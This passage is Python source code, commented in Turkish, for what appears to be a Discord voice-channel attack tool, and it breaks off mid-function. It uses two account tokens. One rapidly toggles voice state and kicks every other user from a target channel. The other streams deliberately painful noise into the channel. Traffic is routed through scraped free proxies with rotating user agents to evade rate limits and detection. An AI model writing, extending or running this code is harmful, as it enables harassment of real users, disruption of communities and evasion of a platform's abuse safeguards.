
import asyncio, aiohttp, json, os, re, random, signal, sys, time, socket, struct, argparse, zlib

try:
    import orjson as _orjson
    def _loads(x):
        return _orjson.loads(x) if isinstance(x, (bytes, bytearray)) else _orjson.loads(x.encode())
    _ORJSON = True
except ImportError:
    def _loads(x): return json.loads(x)
    _ORJSON = False

try:
    import uvloop
    uvloop.install()
    _UVLOOP = True
except ImportError:
    _UVLOOP = False

try:
    import websockets; _WEBSOCKETS_OK = True
except ImportError:
    _WEBSOCKETS_OK = False

try:
    from tenacity import AsyncRetrying, stop_after_attempt, wait_exponential
    _TENACITY = True
except ImportError:
    _TENACITY = False

try:
    import httpx; _HTTPX = True
except ImportError:
    _HTTPX = False

from collections import deque
from contextlib import suppress
from dataclasses import dataclass, field
from urllib.parse import urlparse

try:
    from aiohttp_socks import ProxyConnector
    _SOCKS_OK = True
except ImportError:
    _SOCKS_OK = False; ProxyConnector = None

try:
    import numpy as np
    import opuslib
    import nacl.secret
    from nacl.bindings import crypto_aead_xchacha20poly1305_ietf_encrypt
    _VOICE_OK = True
except ImportError as _e:
    _VOICE_OK = False
    print(f"[!] Ses bağımlılıkları eksik: {_e}")

try:
    from fake_useragent import UserAgent
    _ua = UserAgent()
    def rand_ua(): return _ua.random
except Exception:
    def rand_ua():
        return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"

API = "https://discord.com/api/v10"
GW_URL = "wss://gateway.discord.gg/?v=10&encoding=json"

OP_DISPATCH = 0; OP_HEARTBEAT = 1; OP_IDENTIFY = 2; OP_VOICE_STATE = 4
OP_RESUME = 6; OP_RECONNECT = 7; OP_INVALID = 9; OP_HELLO = 10; OP_HB_ACK = 11

PERM_MOVE_MEMBERS = 1 << 24; PERM_ADMINISTRATOR = 1 << 3
PERM_CONNECT = 1 << 20; PERM_SPEAK = 1 << 21

# ---- tunables (daha hafif default, Termux dostu) ----
OP4_BUDGET = 110; OP4_WINDOW = 60.0
KICK_BUDGET = 85; KICK_WINDOW = 60.0

PROXY_MAX_FAIL = 6
PROXY_CHECK_TIMEOUT = 4.0
PROXY_CHECK_URL = f"{API}/gateway"
REFRESH_INTERVAL = 15.0
POOL_TARGET = 80
MAX_BACKOFF = 1.0
WATCHDOG_INTERVAL = 0.5
WORKER_STALE_SEC = 3.0
TOKEN_LOOP_FLOOR = 0.15
SEND_QUEUE_MAX = 256
RECV_IDLE_LIMIT = 60.0
INITIAL_CHECK_SEM = 100
REFRESH_CHECK_SEM = 100
VOICE_HB_DEFAULT = 41.25
VOICE_WS_RETRY = 3
VOICE_READY_TIMEOUT = 25.0
VOICE_OP4_RETRY_DELAY = 3.0
VOICE_OP4_MAX_RETRY = 8
AUDIO_PROFILES = ["harsh", "extreme", "brown", "white", "alien"]
WS_CONNECT_TIMEOUT = 8.0

SOURCES = [
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/all/data.txt",
]
PROXY_PATTERN = re.compile(r"\b(\d{1,3}(?:\.\d{1,3}){3}):(\d{2,5})\b")

VOICE_CLOSE_CODES = {
    4001: "Unknown opcode", 4002: "Decode error", 4003: "Not authenticated",
    4004: "Authentication failed", 4005: "Already authenticated",
    4006: "Session no longer valid", 4009: "Session timeout",
    4011: "Server not found", 4012: "Unknown protocol",
    4014: "Disconnected (kick/permission)", 4015: "Voice server crashed",
    4016: "Unknown encryption mode (DAVE?)", 4017: "DAVE required",
}
CHANNEL_TYPES = {0:"text",2:"voice",4:"category",5:"announcement",
                 13:"stage",14:"directory",15:"forum",16:"media"}


def classify(p):
    if not p: return p
    if p.startswith(("http://","https://","socks4://","socks5://","socks5h://")):
        return p
    return "http://" + p

def _is_socks(p):
    return bool(p) and p.startswith(("socks4://","socks5://","socks5h://"))

def _parse_endpoint(ep):
    ep = (ep or "").strip()
    if not ep: return ("", 443)
    if ep.startswith("wss://"): ep = ep[6:]
    elif ep.startswith("ws://"): ep = ep[5:]
    if "/" in ep: ep = ep.split("/", 1)[0]
    if ":" in ep:
        host, _, port_s = ep.rpartition(":")
        try: port = int(port_s)
        except ValueError: host, port = ep, 443
    else:
        host, port = ep, 443
    return (host, port)


# ---- Fatal proxy classification ----
_FATAL_PROXY_EXC = (
    aiohttp.ClientHttpProxyError,       # 502 etc
    aiohttp.WSServerHandshakeError,     # 200, not a WS upgrade
    aiohttp.ClientProxyConnectionError,
    aiohttp.ClientConnectorCertificateError,
    aiohttp.ClientConnectorSSLError,
)
_FATAL_OS_EXC = (asyncio.TimeoutError, ConnectionRefusedError,
                 ConnectionResetError, OSError)

def _is_fatal_proxy_error(exc):
    if isinstance(exc, _FATAL_PROXY_EXC): return True
    if isinstance(exc, _FATAL_OS_EXC): return True
    return False

async def _cleanup(ws, sess):
    """Close WS then session, ignore all errors."""
    if ws is not None and not getattr(ws, "closed", True):
        with suppress(Exception): await ws.close()
    if sess is not None:
        with suppress(Exception): await sess.close()

def _make_connector(ssl=False):
    """One-shot connector: force close, limit 1, ssl cleanup."""
    try:
        return aiohttp.TCPConnector(ssl=ssl, limit=1, force_close=True,
                                     enable_cleanup_closed=True)
    except TypeError:
        return aiohttp.TCPConnector(ssl=ssl, limit=1, force_close=True)


async def http_get_proxied(url, proxy, timeout=PROXY_CHECK_TIMEOUT):
    proxy = classify(proxy) if proxy else None
    is_socks = proxy and _is_socks(proxy)
    if is_socks and not _SOCKS_OK:
        return 0
    if is_socks:
        connector = ProxyConnector.from_url(proxy, ssl=False)
    else:
        connector = _make_connector()
    try:
        timeout_obj = aiohttp.ClientTimeout(total=timeout)
        async with aiohttp.ClientSession(connector=connector, timeout=timeout_obj) as s:
            kwargs = dict(ssl=False)
            if not is_socks and proxy:
                kwargs["proxy"] = proxy
            async with s.get(url, **kwargs) as r:
                return r.status
    except BaseException:
        return 0


async def ws_connect_proxied(url, proxy, headers, timeout=WS_CONNECT_TIMEOUT):
    proxy = classify(proxy) if proxy else None
    is_socks = proxy and _is_socks(proxy)
    if is_socks and not _SOCKS_OK:
        raise RuntimeError("aiohttp-socks yok")
    if is_socks:
        connector = ProxyConnector.from_url(proxy, ssl=False)
    else:
        connector = _make_connector()
    session = aiohttp.ClientSession(
        connector=connector,
        timeout=aiohttp.ClientTimeout(total=None, sock_connect=timeout, sock_read=None))
    ws = None
    try:
        kwargs = dict(headers=headers, ssl=False, max_msg_size=0,
                      heartbeat=None, compress=False)
        if not is_socks and proxy:
            kwargs["proxy"] = proxy
        ws = await asyncio.wait_for(session.ws_connect(url, **kwargs), timeout=timeout)
        return ws, session
    except BaseException:
        await _cleanup(ws, session)
        raise


@dataclass
class Config:
    guild_id: str
    channel_id: str
    token: str
    token2: str
    extra_channels: list = field(default_factory=list)
    attackers: int = 30
    duration: int = 0
    webhook_url: str = ""
    log_level: str = "info"
    log_file: str = ""
    audio_profile: str = "harsh"
    token_support: bool = True
    refresh_proxies: bool = True

    def redacted(self, t):
        return f"{t[:6]}...{t[-4:]}" if len(t) > 12 else "***"

    def validate(self):
        if not self.guild_id: raise ValueError("guild_id eksik")
        if not self.channel_id: raise ValueError("channel_id eksik")
        if not self.token: raise ValueError("token eksik")
        if not self.token2: raise ValueError("token2 eksik")
        if self.audio_profile not in AUDIO_PROFILES:
            raise ValueError(f"audio_profile {AUDIO_PROFILES}")


class Log:
    LEVELS = {"debug":0, "info":1, "warn":2, "err":3}
    level = 1
    file = None
    _lock = {}
    @classmethod
    def set_level(cls, lv): cls.level = cls.LEVELS.get(lv, 1)
    @classmethod
    def set_file(cls, path):
        if path:
            try: cls.file = open(path, "a", encoding="utf-8")
            except Exception: cls.file = None
    @classmethod
    def _p(cls, c, tag, lv, msg):
        if cls.LEVELS[lv] < cls.level: return
        key = f"{c}{tag}{msg[:60]}"
        now = time.monotonic()
        if now - cls._lock.get(key, 0) < 0.3: return
        cls._lock[key] = now
        print(f"\033[{c}m[{tag}]\033[0m {msg}", flush=True)
        if cls.file:
            with suppress(Exception):
                cls.file.write(f"[{time.strftime('%H:%M:%S')}] [{tag}] {msg}\n"); cls.file.flush()
    @classmethod
    def debug(cls, m): cls._p("90","~","debug",m)
    @classmethod
    def info(cls, m): cls._p("36","+","info",m)
    @classmethod
    def warn(cls, m): cls._p("33","!","warn",m)
    @classmethod
    def err(cls, m): cls._p("31","-","err",m)
    @classmethod
    def ok(cls, m): cls._p("32","*","info",m)


class ProxyPool:
    def __init__(self):
        self.alive = []; self.known = set(); self.fail_count = {}
        self._idx = 0; self._lock = asyncio.Lock()
        self.new_event = asyncio.Event()
        self.ok_count = 0; self.fail_total = 0
        self.fatal_count = 0
    def size(self): return len(self.alive)
    async def add_bulk(self, proxies):
        async with self._lock:
            added = 0
            for p in proxies:
                p = classify(p)
                if p in self.known: continue
                self.known.add(p); self.alive.append(p); self.fail_count[p] = 0
                added += 1
            if added:
                Log.ok(f"Havuz +{added} (toplam {len(self.alive)})")
                self.new_event.set()
            return added
    def get(self):
        if not self.alive: return None
        self.alive.sort(key=lambda p: self.fail_count.get(p, 0))
        tier_end = len(self.alive)
        for i, p in enumerate(self.alive):
            if self.fail_count.get(p, 0) > 0:
                tier_end = i; break
        if tier_end == 0: tier_end = len(self.alive)
        self._idx = (self._idx + 1) % tier_end
        return self.alive[self._idx]
    def report_fail(self, p, exc=None):
        if not p: return
        self.fail_total += 1
        # Fatal error → burn 3 fails, immediate blacklist likely
        inc = 3 if (exc and _is_fatal_proxy_error(exc)) else 1
        if inc > 1: self.fatal_count += 1
        self.fail_count[p] = self.fail_count.get(p, 0) + inc
        if self.fail_count[p] >= PROXY_MAX_FAIL and p in self.alive:
            with suppress(ValueError): self.alive.remove(p)
    def report_ok(self, p):
        if p:
            self.fail_count[p] = 0; self.ok_count += 1
    def health(self):
        return (f"alive={len(self.alive)} ok={self.ok_count} "
                f"fail={self.fail_total} fatal={self.fatal_count}")
    def save(self, path="proxies.txt"):
        try:
            with open(path, "w", encoding="utf-8") as f:
                for p in self.alive: f.write(p + "\n")
        except Exception: pass


def load_existing(path="proxies.txt"):
    try:
        with open(path, "r", encoding="utf-8") as f:
            raw = [ln.strip() for ln in f if ln.strip() and not ln.lstrip().startswith("#")]
    except FileNotFoundError: return []
    valid = []
    for p in raw:
        p = classify(p)
        try:
            u = urlparse(p)
            if u.hostname and u.port: valid.append(p)
        except Exception: continue
    return valid


class Refresher:
    def __init__(self, pool, stop, sources=None):
        self.pool = pool; self.stop = stop
        self.sources = sources or SOURCES
    async def _fetch(self, url):
        try:
            async with aiohttp.ClientSession(connector=_make_connector(),
                    timeout=aiohttp.ClientTimeout(total=10)) as s:
                async with s.get(url, ssl=False) as r:
                    if r.status == 200: return await r.text()
        except BaseException: pass
        return ""
    async def _check(self, p, sem):
        async with sem:
            status = await http_get_proxied(PROXY_CHECK_URL, p, PROXY_CHECK_TIMEOUT)
            return p if status == 200 else None
    async def cycle(self):
        texts = await asyncio.gather(*[self._fetch(u) for u in self.sources], return_exceptions=True)
        cands = set()
        for t in texts:
            if not isinstance(t, str): continue
            for m in PROXY_PATTERN.finditer(t):
                ip, port = m.group(1), m.group(2)
                if port.isdigit() and 1 <= int(port) <= 65535:
                    cands.add(f"http://{ip}:{port}")
        new = [p for p in cands if p not in self.pool.known]
        if not new: return
        Log.debug(f"Refresher {len(new)} yeni aday")
        random.shuffle(new)
        sem = asyncio.Semaphore(REFRESH_CHECK_SEM)
        tasks = [asyncio.create_task(self._check(p, sem)) for p in new]
        batch = []; added = 0; done = 0
        for fut in asyncio.as_completed(tasks):
            r = await fut; done += 1
            if r:
                batch.append(r); added += 1
                if len(batch) >= 30:
                    await self.pool.add_bulk(batch); batch = []
                if added >= POOL_TARGET:
                    for t in tasks: t.cancel()
                    break
            if done % 100 == 0:
                Log.debug(f"  check {done} → +{added}")
        if batch: await self.pool.add_bulk(batch)
        self.pool.save()
    async def loop(self):
        Log.info(f"Refresher {REFRESH_INTERVAL}s, target={POOL_TARGET}")
        while not self.stop.is_set():
            try: await self.cycle()
            except asyncio.CancelledError: return
            except Exception as e: Log.err(f"refresh {type(e).__name__}: {e}")
            with suppress(asyncio.CancelledError):
                await asyncio.sleep(REFRESH_INTERVAL)


class RateGate:
    def __init__(self, budget, window):
        self.budget = budget; self.window = window; self.times = deque()
    def wait_time(self):
        now = time.monotonic()
        while self.times and now - self.times[0] > self.window: self.times.popleft()
        if len(self.times) >= self.budget:
            return max(0.01, self.window - (now - self.times[0]))
        self.times.append(now); return 0.0


class Webhook:
    def __init__(self, url, stop):
        self.url = url; self.stop = stop; self.q = asyncio.Queue(maxsize=64)
    def send(self, msg):
        if not self.url: return
        with suppress(asyncio.QueueFull): self.q.put_nowait(msg)
    async def run(self):
        if not self.url: return
        try:
            async with aiohttp.ClientSession(connector=_make_connector()) as s:
                while not self.stop.is_set():
                    try: msg = await asyncio.wait_for(self.q.get(), timeout=2.0)
                    except asyncio.TimeoutError: continue
                    except asyncio.CancelledError: return
                    with suppress(Exception):
                        await s.post(self.url, json={"content": msg[:1900]},
                                     timeout=aiohttp.ClientTimeout(total=5))
        except asyncio.CancelledError:
            raise


# ---------------- GatewayClient (token1) ----------------
class GatewayClient:
    def __init__(self, cfg, pool, stop, shared, webhook=None):
        self.cfg = cfg; self.pool = pool; self.stop = stop; self.shared = shared
        self.webhook = webhook
        self.proxy = pool.get()
        self.ws = None; self.ws_session = None
        self.seq = None; self.session_id = None; self.resume_gw = None
        self.hb_task = None; self.hb_interval = 41.25
        self.missed_acks = 0; self.resume_failures = 0
        self.ready = False; self.last_recv = 0.0
        self.send_queue = asyncio.Queue(maxsize=SEND_QUEUE_MAX)
        self.op4_gate = RateGate(OP4_BUDGET, OP4_WINDOW)
        self.kick_gate = RateGate(KICK_BUDGET, KICK_WINDOW)
        self.channels = [cfg.channel_id] + list(cfg.extra_channels)
        self.ch_idx = 0
        self._fatal = False
        self.metrics = {"sent":0,"recv":0,"kicks":0,"reconnects":0,"op4":0,
                        "mute":0,"deaf":0}

    async def _connect(self):
        # Cleanup previous attempt
        await _cleanup(self.ws, self.ws_session)
        self.ws = None; self.ws_session = None

        headers = {"User-Agent": rand_ua(), "Origin": "https://discord.com"}
        tag = f"[{self.proxy}]" if self.proxy else "[direct]"
        try:
            self.ws, self.ws_session = await ws_connect_proxied(
                (self.resume_gw or GW_URL), self.proxy, headers, timeout=WS_CONNECT_TIMEOUT)
            Log.info(f"t1 gw açık {tag}")
            self.pool.report_ok(self.proxy)
            self.last_recv = time.monotonic()
            return True
        except asyncio.CancelledError:
            raise
        except BaseException as e:
            Log.debug(f"t1 gw fail {tag}: {type(e).__name__}")
            self.pool.report_fail(self.proxy, exc=e)
            self.proxy = self.pool.get()
            return False

    def _enqueue(self, op, d):
        try: self.send_queue.put_nowait((op, d))
        except asyncio.QueueFull:
            with suppress(asyncio.QueueEmpty): self.send_queue.get_nowait()
            with suppress(asyncio.QueueFull): self.send_queue.put_nowait((op, d))

    async def _sender(self):
        while not self.stop.is_set() and self.ws and not self.ws.closed:
            try: op, d = await asyncio.wait_for(self.send_queue.get(), timeout=1.0)
            except asyncio.TimeoutError: continue
            except asyncio.CancelledError: return
            try:
                await asyncio.wait_for(self.ws.send_json({"op": op, "d": d}), timeout=4.0)
                self.metrics["sent"] += 1
            except asyncio.CancelledError:
                return
            except BaseException:
                with suppress(Exception): await self.ws.close()
                return

    def _identify(self):
        self._enqueue(OP_IDENTIFY, {
            "token": self.cfg.token, "capabilities": 125,
            "properties": {"os":"Windows","browser":"Chrome","device":"",
                           "browser_version":"120.0.0.0","os_version":"10",
                           "browser_user_agent": rand_ua()},
            "compress": False,
            "presence": {"status":"online","since":0,"activities":[],"afk":False},
            "guild_subscriptions": True,
        })

    def _resume(self):
        if not self.session_id or self.seq is None: self._identify(); return
        self._enqueue(OP_RESUME, {"token": self.cfg.token,
                                   "session_id": self.session_id, "seq": self.seq})

    async def _heartbeat(self):
        while not self.stop.is_set() and self.ws and not self.ws.closed:
            if self.missed_acks >= 2:
                with suppress(Exception): await self.ws.close()
                return
            self.missed_acks += 1
            self._enqueue(OP_HEARTBEAT, self.seq)
            with suppress(asyncio.CancelledError):
                await asyncio.sleep(self.hb_interval)

    def _update_user(self, uid, ch):
        if not uid: return
        users = self.shared["voice_users"]
        for s in users.values(): s.discard(uid)
        if ch: users.setdefault(ch, set()).add(uid)

    async def _on(self, t, d):
        if t == "READY":
            self.session_id = d["session_id"]
            self.resume_gw = d.get("resume_gateway_url")
            self.shared["self_id"] = d["user"]["id"]
            self.ready = True; self.resume_failures = 0
            Log.ok(f"t1 READY ({d['user']['username']})")
        elif t == "RESUMED":
            self.ready = True; Log.ok("t1 RESUMED")
        elif t == "GUILD_CREATE":
            for vs in d.get("voice_states", []):
                self._update_user(vs.get("user_id"), vs.get("channel_id"))
            roles = {r["id"]: r for r in d.get("roles", [])}
            ev = roles.get(d["id"])
            perms = int(ev["permissions"]) if ev else 0
            me = next((m for m in d.get("members", []) if m["user"]["id"] == self.shared.get("self_id")), None)
            if me:
                for rid in me.get("roles", []):
                    r = roles.get(rid)
                    if r: perms |= int(r["permissions"])
            if (perms & PERM_ADMINISTRATOR) or (perms & PERM_MOVE_MEMBERS):
                if not self.shared.get("have_move"): Log.ok("t1 MOVE_MEMBERS")
                self.shared["have_move"] = True
        elif t == "VOICE_STATE_UPDATE":
            self._update_user(d.get("user_id"), d.get("channel_id"))

    async def _read(self):
        try:
            while not self.stop.is_set():
                try: msg = await asyncio.wait_for(self.ws.receive(), timeout=RECV_IDLE_LIMIT)
                except asyncio.TimeoutError:
                    with suppress(Exception): await self.ws.close()
                    return
                self.last_recv = time.monotonic()
                self.metrics["recv"] += 1
                if msg.type == aiohttp.WSMsgType.TEXT:
                    try: pkt = _loads(msg.data)
                    except Exception: continue
                    op = pkt.get("op"); t = pkt.get("t"); d = pkt.get("d")
                    if pkt.get("s") is not None: self.seq = pkt["s"]
                    if op == OP_HELLO:
                        self.hb_interval = d["heartbeat_interval"] / 1000.0
                        self.missed_acks = 0
                        if self.hb_task: self.hb_task.cancel()
                        self.hb_task = asyncio.create_task(self._heartbeat())
                        self._resume()
                    elif op == OP_HB_ACK: self.missed_acks = 0
                    elif op == OP_HEARTBEAT: self._enqueue(OP_HEARTBEAT, self.seq)
                    elif op == OP_RECONNECT: return
                    elif op == OP_INVALID:
                        self.resume_failures += 1
                        if self.resume_failures >= 2 or not d: self.session_id = None
                        return
                    elif op == OP_DISPATCH and t: await self._on(t, d)
                elif msg.type in (aiohttp.WSMsgType.CLOSE,
                                   aiohttp.WSMsgType.CLOSING,
                                   aiohttp.WSMsgType.CLOSED):
                    code = msg.data
                    if code == 4004:
                        Log.err("t1 4004 AUTH FAIL — token1 geçersiz, çıkılıyor")
                        self._fatal = True; self.stop.set()
                    return
                elif msg.type == aiohttp.WSMsgType.ERROR:
                    return
        except (asyncio.CancelledError, aiohttp.ClientError, ConnectionError):
            return
        except Exception:
            return

    async def _token_support(self):
        while not self.stop.is_set() and not self._fatal:
            if not self.ready or not self.ws or self.ws.closed:
                await asyncio.sleep(0.2); continue
            ch = self.channels[self.ch_idx % len(self.channels)]
            self.ch_idx += 1
            w = self.op4_gate.wait_time()
            if w: await asyncio.sleep(w); continue
            self._enqueue(OP_VOICE_STATE, {"guild_id": self.cfg.guild_id, "channel_id": ch,
                                            "self_mute": False, "self_deaf": False})
            self.metrics["op4"] += 1
            await asyncio.sleep(TOKEN_LOOP_FLOOR)
            w = self.op4_gate.wait_time()
            if w: await asyncio.sleep(w); continue
            self._enqueue(OP_VOICE_STATE, {"guild_id": self.cfg.guild_id, "channel_id": None,
                                            "self_mute": False, "self_deaf": False})
            self.metrics["op4"] += 1
            await asyncio.sleep(TOKEN_LOOP_FLOOR)

    async def _kick(self):
        while not self.stop.is_set() and not self._fatal:
            await asyncio.sleep(0.6)
            if not self.ready or not self.shared.get("have_move"): continue
            users = list(self.shared["voice_users"].get(self.cfg.channel_id, set()))
            me = self.shared.get("self_id")
            for uid in users:
                if uid == me: continue
                w = self.kick_gate.wait_time()
                if w: await asyncio.sleep(w); continue
                self._enqueue(OP_VOICE_STATE, {"guild_id": self.cfg.guild_id, "channel_id": None,
                                                "self_mute": False, "self_deaf": False, "user_id": uid})
                self.metrics["kicks"] += 1

    async def _spam_toggles(self):
        while not self.stop.is_set() and not self._fatal:
            if not self.ready or not self.ws or self.ws.closed:
                await asyncio.sleep(0.5); continue
            for key, field, val in [("mute", "self_mute", True), ("deaf", "self_deaf", True)]:
                w = self.op4_gate.wait_time()
                if w: await asyncio.sleep(w); continue
                d = {"guild_id": self.cfg.guild_id, "channel_id": self.cfg.channel_id,
                     "self_mute": False, "self_deaf": False}
                d[field] = val
                self._enqueue(OP_VOICE_STATE, d)
                self.metrics[key] += 1
                self.metrics["op4"] += 1
            await asyncio.sleep(0.5)

    async def run(self):
        backoff = 0.3
        while not self.stop.is_set() and not self._fatal:
            self.ready = False
            if not await self._connect():
                await asyncio.sleep(backoff)
                backoff = min(MAX_BACKOFF, backoff * 1.5); continue
            backoff = 0.3; self.metrics["reconnects"] += 1
            tasks = [asyncio.create_task(self._read()),
                     asyncio.create_task(self._sender()),
                     asyncio.create_task(self._kick())]
            if getattr(self.cfg, "token_support", True):
                tasks.append(asyncio.create_task(self._token_support()))
                tasks.append(asyncio.create_task(self._spam_toggles()))
            try:
                await asyncio.gather(*tasks, return_exceptions=True)
            finally:
                for t in tasks: t.cancel()
                with suppress(asyncio.CancelledError):
                    await asyncio.gather(*tasks, return_exceptions=True)
                if self.hb_task:
                    self.hb_task.cancel()
                    with suppress(Exception): await asyncio.gather(self.hb_task, return_exceptions=True)
                await _cleanup(self.ws, self.ws_session)
                self.ws = None; self.ws_session = None
            with suppress(asyncio.CancelledError):
                await asyncio.sleep(0.2)


# ---------------- VoiceAttacker (token2) ----------------
class VoiceAttacker:
    def __init__(self, cfg, pool, stop, shared, webhook=None, voice_direct=False):
        self.cfg = cfg; self.pool = pool; self.stop = stop; self.shared = shared
        self.webhook = webhook
        self.token = cfg.token2
        self.voice_direct = voice_direct

        self.gw_ws = None; self.gw_session = None
        self.voice_ws = None; self.voice_session = None
        self.udp_sock = None; self.server_addr = None
        self.self_id = None; self.seq = None
        self.hb_interval = VOICE_HB_DEFAULT
        self.hb_task = None; self.voice_hb_task = None
        self.voice_session_id = None; self.voice_token = None; self.voice_endpoint = None
        self._voice_ready = asyncio.Event()
        self._audio_ready = asyncio.Event()
        self._guild_ready = asyncio.Event()
        self._op4_retry_count = 0
        self._op4_watchdog_task = None
        self._op4_send_queue = asyncio.Queue(maxsize=16)
        self._op4_sender_task = None
        self._guild_timeout_task = None
        self._fatal = False

        self.encoder = None
        self.ssrc = None; self.secret_key = None; self.mode = None
        self.rtp_seq = random.randint(0, 0xFFFF)
        self.rtp_ts = random.randint(0, 0xFFFFFFFF)
        self.crypto_counter = 0
        self.audio_profile = cfg.audio_profile
        self.dave_version = 0

        self.metrics = {"gw_reconnects":0,"voice_reconnects":0,"frames":0,
                        "handshake":0,"desc":0,"udp_ok":0,"dave":0,"failed":0,
                        "op4":0,"close_codes":{}}

    def _init_audio(self):
        if self.encoder is None:
            self.encoder = opuslib.Encoder(48000, 1, opuslib.APPLICATION_AUDIO)
            with suppress(Exception): self.encoder.bitrate = 510000
            with suppress(Exception): self.encoder.complexity = 10
            with suppress(Exception): self.encoder.signal = opuslib.SIGNAL_MUSIC
            with suppress(Exception): self.encoder.vbr = 0
            with suppress(Exception): self.encoder.force_channels = opuslib.CHANNELS_MONO

    def _harsh_pcm(self, n=960):
        rng = np.random.default_rng()
        t = np.arange(n) / 48000.0
        if self.audio_profile == "extreme":
            base = np.zeros(n)
            for f in [20,30,55,80,110,180,220,330,440,660,880,1320,1760,3520,7040]:
                base += np.sign(np.sin(2*np.pi*f*t)) * 0.5
            base = np.clip(base * 2.5, -1, 1)
            return (base * 32767).astype(np.int16).tobytes()
        if self.audio_profile == "brown":
            brown = np.cumsum(rng.uniform(-1,1,n))
            brown -= np.mean(brown); brown /= max(1e-6, np.max(np.abs(brown)))
            return (brown * 32767).astype(np.int16).tobytes()
        if self.audio_profile == "white":
            return (rng.uniform(-1,1,n) * 32767).astype(np.int16).tobytes()
        if self.audio_profile == "alien":
            freq = 500 + 2000 * np.sin(2*np.pi*3*t)
            sig = np.sin(2*np.pi*np.cumsum(freq)/48000.0)
            sig = np.clip(sig*1.8, -1, 1)
            return (sig * 32767).astype(np.int16).tobytes()
        waves = [30,55,110,220,440,1760,3520,7000]
        mixed = np.zeros(n)
        for i, f in enumerate(waves):
            mixed += np.sign(np.sin(2*np.pi*f*t)) * (0.95 - i*0.08)
        mixed += (2*(t*3000 % 1)-1) * 0.55
        mixed += rng.uniform(-1,1,n) * 0.85
        am = 0.5 + 0.5*np.sign(np.sin(2*np.pi*100*t))
        mixed *= am
        mixed = np.clip(mixed * 1.6, -1, 1)
        return (mixed * 32767).astype(np.int16).tobytes()

    def _rtp_header(self):
        self.rtp_seq = (self.rtp_seq + 1) & 0xFFFF
        self.rtp_ts = (self.rtp_ts + 960) & 0xFFFFFFFF
        return struct.pack(">BBHII", 0x80, 0x78, self.rtp_seq, self.rtp_ts, self.ssrc)

    def _check_voice_ready(self):
        if self.voice_session_id and self.voice_token and self.voice_endpoint:
            if not self._voice_ready.is_set():
                Log.ok(f"t2 voice info hazır (sid={self.voice_session_id[:8]}...)")
                self._voice_ready.set()
                if self.webhook: self.webhook.send("[t2] voice info ready")

    def _enqueue_op4(self):
        with suppress(asyncio.QueueFull):
            self._op4_send_queue.put_nowait({
                "guild_id": self.cfg.guild_id, "channel_id": self.cfg.channel_id,
                "self_mute": False, "self_deaf": False})

    async def _op4_sender(self):
        while not self.stop.is_set() and not self._fatal:
            try: payload = await asyncio.wait_for(self._op4_send_queue.get(), timeout=1.0)
            except asyncio.TimeoutError: continue
            except asyncio.CancelledError: return
            if not self.gw_ws or self.gw_ws.closed: continue
            try:
                await asyncio.wait_for(
                    self.gw_ws.send_json({"op": OP_VOICE_STATE, "d": payload}), timeout=4.0)
                self.metrics["op4"] += 1
                Log.debug(f"t2 op4 sent (attempt #{self._op4_retry_count+1})")
            except asyncio.CancelledError: return
            except BaseException as e:
                Log.debug(f"t2 op4 send err {type(e).__name__}")

    async def _op4_watchdog(self):
        while not self.stop.is_set() and not self._fatal:
            await asyncio.sleep(VOICE_OP4_RETRY_DELAY)
            if self.voice_session_id:
                self._op4_retry_count = 0; continue
            if not self._guild_ready.is_set(): continue
            if self.gw_ws and not self.gw_ws.closed:
                self._op4_retry_count += 1
                if self._op4_retry_count > VOICE_OP4_MAX_RETRY:
                    Log.warn(f"t2 op4 retry limit ({VOICE_OP4_MAX_RETRY}) — reconnecting gw")
                    with suppress(Exception): await self.gw_ws.close()
                    return
                if self._op4_retry_count == 3:
                    Log.warn("t2 op4 3x, VSU yok — CONNECT permi/kanal tipi/üyelik kontrol et")
                self._enqueue_op4()

    async def _guild_timeout_watchdog(self):
        await asyncio.sleep(25.0)
        if not self._guild_ready.is_set() and self.self_id and not self.stop.is_set():
            Log.err(f"t2 GUILD_CREATE {self.cfg.guild_id} 25s içinde gelmedi")

    async def _gateway_loop(self):
        while not self.stop.is_set() and not self._fatal:
            try: await self._gateway_once()
            except asyncio.CancelledError: return
            except Exception as e: Log.err(f"t2 gw {type(e).__name__}: {e}")
            self._voice_ready.clear(); self._audio_ready.clear(); self._guild_ready.clear()
            self.metrics["gw_reconnects"] += 1
            await asyncio.sleep(1.5)

    async def _gateway_once(self):
        proxy = None if self.voice_direct else self.pool.get()
        try:
            self.gw_ws, self.gw_session = await ws_connect_proxied(GW_URL, proxy, {
                "User-Agent": rand_ua(), "Origin": "https://discord.com"})
        except asyncio.CancelledError:
            raise
        except BaseException as e:
            self.pool.report_fail(proxy, exc=e)
            raise
        self.pool.report_ok(proxy)
        Log.info(f"t2 gw açık [{proxy or 'direct'}]")

        self._op4_retry_count = 0
        self.voice_session_id = None
        self._guild_ready.clear()

        if self._op4_sender_task: self._op4_sender_task.cancel()
        self._op4_sender_task = asyncio.create_task(self._op4_sender())
        if self._op4_watchdog_task: self._op4_watchdog_task.cancel()
        self._op4_watchdog_task = asyncio.create_task(self._op4_watchdog())
        if self._guild_timeout_task: self._guild_timeout_task.cancel()
        self._guild_timeout_task = asyncio.create_task(self._guild_timeout_watchdog())

        try:
            while not self.stop.is_set() and not self._fatal:
                try:
                    msg = await asyncio.wait_for(self.gw_ws.receive(), timeout=RECV_IDLE_LIMIT)
                except asyncio.TimeoutError:
                    Log.debug("t2 gw recv timeout, reconnecting"); return

                if msg.type == aiohttp.WSMsgType.TEXT:
                    try: pkt = _loads(msg.data)
                    except Exception: continue
                elif msg.type in (aiohttp.WSMsgType.CLOSE,
                                   aiohttp.WSMsgType.CLOSING,
                                   aiohttp.WSMsgType.CLOSED):
